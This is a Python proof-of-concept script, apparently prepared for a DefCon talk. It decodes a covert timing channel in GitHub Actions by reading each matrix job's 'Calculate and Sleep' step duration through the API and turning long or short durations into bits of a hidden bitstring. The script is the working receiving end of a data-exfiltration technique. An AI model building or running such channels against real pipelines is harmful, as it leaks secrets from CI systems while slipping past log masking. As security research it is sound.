#!/usr/bin/env python3
"""
Timing Channel Decoder.
Analyzes API step durations to reconstruct a bitstring.

Logic:
1. Fetch all jobs for a run.
2. Find steps named "Calculate and Sleep".
3. Extract `started_at` and `completed_at`.
4. Calculate duration.
   > 3.5s => '1'
   < 3.5s => '0'
5. Sort by matrix index (embedded in job name or assumed from job list order? 
   GitHub API returns jobs. The matrix index is usually in the job name `transmit (5)`).
"""

import argparse
import sys
import os
import urllib.request
import urllib.error
import json
import re
from datetime import datetime

# Threshold to separate 1.0s (0) from 6.0s (1)
# With overhead, 1.0s might be 2-3s. 6.0s might be 7-8s.
# 3.5s is a safe midpoint.
THRESHOLD_SECONDS = 3.5

def parse_iso8601(timestamp):
    # '2023-10-01T12:00:00Z'
    # Python 3.11 supports 'Z' in fromisoformat
    if timestamp.endswith('Z'):
        timestamp = timestamp[:-1] + '+00:00'
    return datetime.fromisoformat(timestamp)

def get_jobs(repo, run_id, token):
    """Fetches all jobs for the run."""
    jobs = []
    page = 1
    while True:
        url = f"https://api.github.com/repos/{repo}/actions/runs/{run_id}/jobs?per_page=100&page={page}"
        headers = {
            "Authorization": f"Bearer {token}",
            "Accept": "application/vnd.github.v3+json",
             "User-Agent": "DefCon-PoC-Timing"
        }
        try:
            req = urllib.request.Request(url, headers=headers)
            with urllib.request.urlopen(req) as response:
                data = json.loads(response.read().decode())
                batch = data.get("jobs", [])
                if not batch:
                    break
                jobs.extend(batch)
                if len(batch) < 100:
                    break
                page += 1
        except Exception as e:
            print(f"Error fetching jobs: {e}", file=sys.stderr)
            sys.exit(1)
            
    return jobs

def extract_bits(jobs):
    bits = {}
    
    # Regex to find matrix index in job name: "transmit (12)" or "transmit (12, ...)"
    # The job name format depends on the matrix parameters.
    # Usually "transmit (5)"
    name_pattern = re.compile(r"transmit \s*\((\d+)\)")
    
    for job in jobs:
        # Check job name for index
        match = name_pattern.search(job["name"])
        if not match:
            continue
            
        index = int(match.group(1))
        
        # Find the specific step
        target_step = None
        for step in job.get("steps", []):
            if step["name"] == "Calculate and Sleep":
                target_step = step
                break
        
        if not target_step:
            continue
            
        if target_step["conclusion"] != "success":
            print(f"Warning: Step for index {index} failed/skipped. Treating as missing.", file=sys.stderr)
            continue

        start_ts = target_step.get("started_at")
        end_ts = target_step.get("completed_at")
        
        if not start_ts or not end_ts:
            continue
            
        start = parse_iso8601(start_ts)
        end = parse_iso8601(end_ts)
        duration = (end - start).total_seconds()
        
        bit = 1 if duration > THRESHOLD_SECONDS else 0
        bits[index] = bit
        # print(f"DEBUG: Index {index} Duration {duration:.2f}s -> {bit}", file=sys.stderr)

    return bits

def main():
    parser = argparse.ArgumentParser(description="Decode Timing Channel.")
    parser.add_argument("--repo", required=True)
    
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--run-id", help="Run ID")
    group.add_argument("--run-url", help="Run URL")
    
    parser.add_argument("--token", help="GitHub PAT")
    parser.add_argument("--compare", help="Expected bitstring (prefix) to verify correctness.")
    
    args = parser.parse_args()
    token = args.token or os.environ.get("GITHUB_TOKEN") or os.environ.get("GH_TOKEN")
    
    if not token:
        print("Error: Token required.", file=sys.stderr)
        sys.exit(1)

    # Resolve Run ID
    run_id = args.run_id
    if args.run_url:
        match = re.search(r"runs/(\d+)", args.run_url)
        if match:
            run_id = match.group(1)
        else:
            print("Error: Invalid Run URL", file=sys.stderr)
            sys.exit(1)

    print(f"[*] Analyzing Run {run_id} in {args.repo}...", file=sys.stderr)
    jobs = get_jobs(args.repo, run_id, token)
    bits_map = extract_bits(jobs)
    
    if not bits_map:
        print("Error: No valid timing data found. Check workflow names/steps.", file=sys.stderr)
        sys.exit(1)

    # Reconstruct
    max_idx = max(bits_map.keys())
    bitstring_chars = []
    
    for i in range(max_idx + 1):
        if i in bits_map:
            bitstring_chars.append(str(bits_map[i]))
        else:
            bitstring_chars.append("?") # Missing data

    bitstring = "".join(bitstring_chars)
    print(f"Recovered Bitstring ({len(bitstring)} bits):")
    print(bitstring)
    
    if "?" in bitstring:
        print("Warning: Some bits were missing/skipped.")

    if args.compare:
        clean_compare = args.compare.replace(" ", "").strip()
        if bitstring == clean_compare:
            print("\n[SUCCESS] Bitstring matches expected value.")
        else:
            # Check prefix
            if bitstring.startswith(clean_compare):
                 print("\n[SUCCESS] Bitstring prefix matches.")
            else:
                 print("\n[FAIL] Mismatch against expected.")
                 print(f"Expected: {clean_compare}")
                 print(f"Got:      {bitstring}")
                 sys.exit(1)

if __name__ == "__main__":
    main()
